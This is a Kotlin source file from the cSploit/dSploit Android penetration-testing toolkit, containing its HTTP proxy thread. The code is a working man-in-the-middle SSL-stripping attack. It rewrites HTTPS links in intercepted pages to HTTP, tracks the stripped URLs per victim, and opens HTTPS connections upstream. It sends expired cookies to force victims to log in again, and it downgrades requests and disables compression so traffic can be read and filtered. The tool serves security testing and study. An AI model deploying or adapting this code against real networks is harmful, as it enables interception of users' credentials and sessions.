/*
 * This file is part of the dSploit.
 *
 * Copyleft of Simone Margaritelli aka evilsocket <evilsocket@gmail.com>
 *
 * dSploit is free software: you can redistribute it and/or modify
 * it under the terms of the GNU General Public License as published by
 * the Free Software Foundation, either version 3 of the License, or
 * (at your option) any later version.
 *
 * dSploit is distributed in the hope that it will be useful,
 * but WITHOUT ANY WARRANTY; without even the implied warranty of
 * MERCHANTABILITY or FITNESS FOR A PARTICULAR PURPOSE.  See the
 * GNU General Public License for more details.
 *
 * You should have received a copy of the GNU General Public License
 * along with dSploit.  If not, see <http://www.gnu.org/licenses/>.
 */
package org.csploit.android.net.http.proxy

import org.csploit.android.core.Logger
import org.csploit.android.core.Profiler
import org.csploit.android.core.System
import org.csploit.android.net.http.RequestParser
import org.csploit.android.net.http.proxy.Proxy.OnRequestListener
import java.io.BufferedOutputStream
import java.io.BufferedReader
import java.io.ByteArrayInputStream
import java.io.IOException
import java.io.InputStream
import java.io.InputStreamReader
import java.io.OutputStream
import java.net.Socket
import java.util.ArrayList
import java.util.regex.Matcher
import java.util.regex.Pattern
import javax.net.SocketFactory
import javax.net.ssl.SSLSocketFactory

open class ProxyThread @Throws(IOException::class) constructor(
    socket: Socket,
    listener: OnRequestListener?,
    filters: ArrayList<Proxy.ProxyFilter>?,
    hostRedirection: String?,
    portRedirection: Int
) : Thread("ProxyThread") {

    private var mSocket: Socket? = null
    private var mWriter: BufferedOutputStream? = null
    private var mReader: InputStream? = null
    private var mServerName: String? = null
    private var mServer: Socket? = null
    private var mServerReader: InputStream? = null
    private var mServerWriter: OutputStream? = null
    private var mRequestListener: OnRequestListener? = null
    private var mFilters: ArrayList<Proxy.ProxyFilter>? = null
    private var mHostRedirect: String? = null
    private var mPortRedirect: Int = 80
    private var mSocketFactory: SocketFactory? = null

    init {
        mSocket = socket
        // Bound how long a client can hold this thread without sending its
        // request. (The response path reads from the server socket, not this
        // one, so streaming is not cut by this timeout.)
        mSocket!!.soTimeout = 30000
        mWriter = null
        mReader = mSocket!!.getInputStream()
        mRequestListener = listener
        mFilters = filters
        mHostRedirect = hostRedirection
        mPortRedirect = portRedirection
        mSocketFactory = SSLSocketFactory.getDefault()
    }

    override fun run() {
        // True once the response stream has been handed to a StreamThread,
        // which then owns (and closes) the client writer and server reader.
        var handedOff = false

        try {
            // Apache's default header limit is 8KB.
            val buffer = ByteArray(MAX_REQUEST_SIZE)
            var read = 0

            val client: String = mSocket!!.inetAddress.hostAddress!!

            Logger.debug("Connection from " + client)

            Profiler.instance().profile("proxy request read")

            // Read the header and rebuild it
            read = mReader!!.read(buffer, 0, MAX_REQUEST_SIZE)
            if (read > 0) {
                Profiler.instance().profile("proxy request parse")

                val byteArrayInputStream = ByteArrayInputStream(buffer, 0, read)
                val bReader = BufferedReader(InputStreamReader(byteArrayInputStream))
                val builder = StringBuilder()
                var line: String? = bReader.readLine()
                val headers = ArrayList<String>()
                var headersProcessed = false

                while (line != null) {
                    var currentLine: String = line
                    if (!headersProcessed) {
                        headers.add(currentLine)

                        // \r\n\r\n received ?
                        if (currentLine.trim().isEmpty())
                            headersProcessed = true
                        // Set protocol version to 1.0 since we don't support chunked transfer encoding ( yet )
                        else if (currentLine.contains("HTTP/1.1"))
                            currentLine = currentLine.replace("HTTP/1.1", "HTTP/1.0")
                        // Fix headers
                        else if (currentLine.indexOf(':') != -1) {
                            val split = Pattern.compile(":").split(currentLine, 2)
                            var header: String? = split[0].trim()
                            var value = split[1].trim()

                            // Set encoding to identity since we are not handling gzipped streams
                            if (header == RequestParser.ACCEPT_ENCODING_HEADER)
                                value = "identity"
                            // Can't easily handle keep alive connections with blocking sockets
                            else if (header == RequestParser.CONNECTION_HEADER)
                                value = "close"
                            // Keep requesting fresh files and ignore any cache instance
                            else if (header == RequestParser.IF_MODIFIED_SINCE_HEADER ||
                                header == RequestParser.CACHE_CONTROL_HEADER
                            )
                                header = null
                            // Extract the real request target.
                            else if (header == RequestParser.HOST_HEADER)
                                mServerName = if (mHostRedirect == null) value else mHostRedirect

                            if (header != null)
                                currentLine = header + ": " + value
                        }
                    }

                    // build the patched request
                    builder.append(currentLine + "\n")
                    line = bReader.readLine()
                }

                // any real host found ?
                if (mServerName != null) {
                    Profiler.instance().profile("getUrlFromRequest")

                    val millis = java.lang.System.currentTimeMillis()
                    Logger.debug("Connection to " + mServerName)

                    val request = builder.toString()
                    val url = RequestParser.getUrlFromRequest(mServerName, request)
                    var response: String? = null
                    var https = false

                    Profiler.instance().profile("DNS Resolution")

                    // connect to host
                    if (mHostRedirect == null) {
                        if (url != null &&
                            System.getSettings().getBoolean("PREF_HTTPS_REDIRECT", true) &&
                            HTTPSMonitor.getInstance().hasURL(client, url)
                        ) {
                            Logger.warning("Found stripped HTTPS url : " + url)

                            if (!CookieCleaner.getInstance()
                                    .isClean(client, mServerName, request)
                            ) {
                                Logger.warning("Sending expired cookie for " + mServerName)

                                response = CookieCleaner.getInstance()
                                    .getExpiredResponse(request, mServerName)

                                CookieCleaner.getInstance().addCleaned(client, mServerName)
                            }

                            https = true
                            mServer = DNSCache.getInstance()
                                .connect(mSocketFactory!!, mServerName!!, HTTPS_SERVER_PORT)
                        } else {
                            mServer = DNSCache.getInstance()
                                .connect(mServerName!!, HTTP_SERVER_PORT)

                            Logger.debug(
                                client + " > " + mServerName + " [" +
                                        (java.lang.System.currentTimeMillis() - millis) +
                                        " ms ]"
                            )
                        }
                    }
                    // just redirect requests
                    else
                        mServer = DNSCache.getInstance().connect(mServerName!!, mPortRedirect)

                    if (mRequestListener != null) {
                        Profiler.instance().profile("onRequest handler")

                        mRequestListener!!.onRequest(https, client, mServerName, headers)
                    }

                    mWriter = BufferedOutputStream(mSocket!!.getOutputStream())

                    if (response != null) {
                        mWriter!!.write(response.toByteArray())
                        mWriter!!.flush()
                        mWriter!!.close()
                    } else {
                        mServerReader = mServer!!.getInputStream()
                        mServerWriter = mServer!!.getOutputStream()

                        Profiler.instance().profile("request write")

                        // send the patched request
                        mServerWriter!!.write(request.toByteArray())
                        mServerWriter!!.flush()

                        Profiler.instance().profile("StreamThread")

                        // start the stream session with specified filters
                        StreamThread(
                            client, mServerReader, mWriter,
                            object : Proxy.ProxyFilter {
                                override fun onDataReceived(
                                    headers: String?,
                                    dataInput: String?
                                ): String? {
                                    var data: String? = dataInput
                                    if (System.getSettings()
                                            .getBoolean("PREF_HTTPS_REDIRECT", true)
                                    ) {
                                        // first of all, get rid of every HTTPS url
                                        val match: Matcher = LINK_PATTERN.matcher(data!!)
                                        while (match.find()) {
                                            val url = match.group(1)!!
                                            val stripped = url.replace("https://", "http://")
                                                .replace("&amp;", "&")

                                            data = data!!.replace(url, stripped)

                                            HTTPSMonitor.getInstance().addURL(client, stripped)
                                        }
                                    }

                                    // apply each provided filter
                                    for (filter in mFilters!!) {
                                        data = filter.onDataReceived(headers, data)
                                    }

                                    return data
                                }
                            })

                        handedOff = true

                        Profiler.instance().emit()
                    }
                }
            } else {
                mReader!!.close()
            }
        } catch (e: IOException) {
        } finally {
            if (!handedOff) {
                // No StreamThread took over: close everything we opened instead
                // of leaking the client (and possibly server) socket.
                try {
                    if (mWriter != null)
                        mWriter!!.close()
                } catch (e: IOException) {
                }

                try {
                    if (mReader != null)
                        mReader!!.close()
                } catch (e: IOException) {
                }

                try {
                    if (mSocket != null)
                        mSocket!!.close()
                } catch (e: IOException) {
                }

                try {
                    if (mServer != null)
                        mServer!!.close()
                } catch (e: IOException) {
                }
            }
        }
    }

    companion object {
        private const val MAX_REQUEST_SIZE = 8192
        private const val HTTP_SERVER_PORT = 80
        private const val HTTPS_SERVER_PORT = 443
        private val LINK_PATTERN: Pattern = Pattern.compile(
            "(https://[\\w\\d:#@%/;$()~_?\\+-=\\\\\\.&]*)",
            Pattern.CASE_INSENSITIVE
        )
    }
}
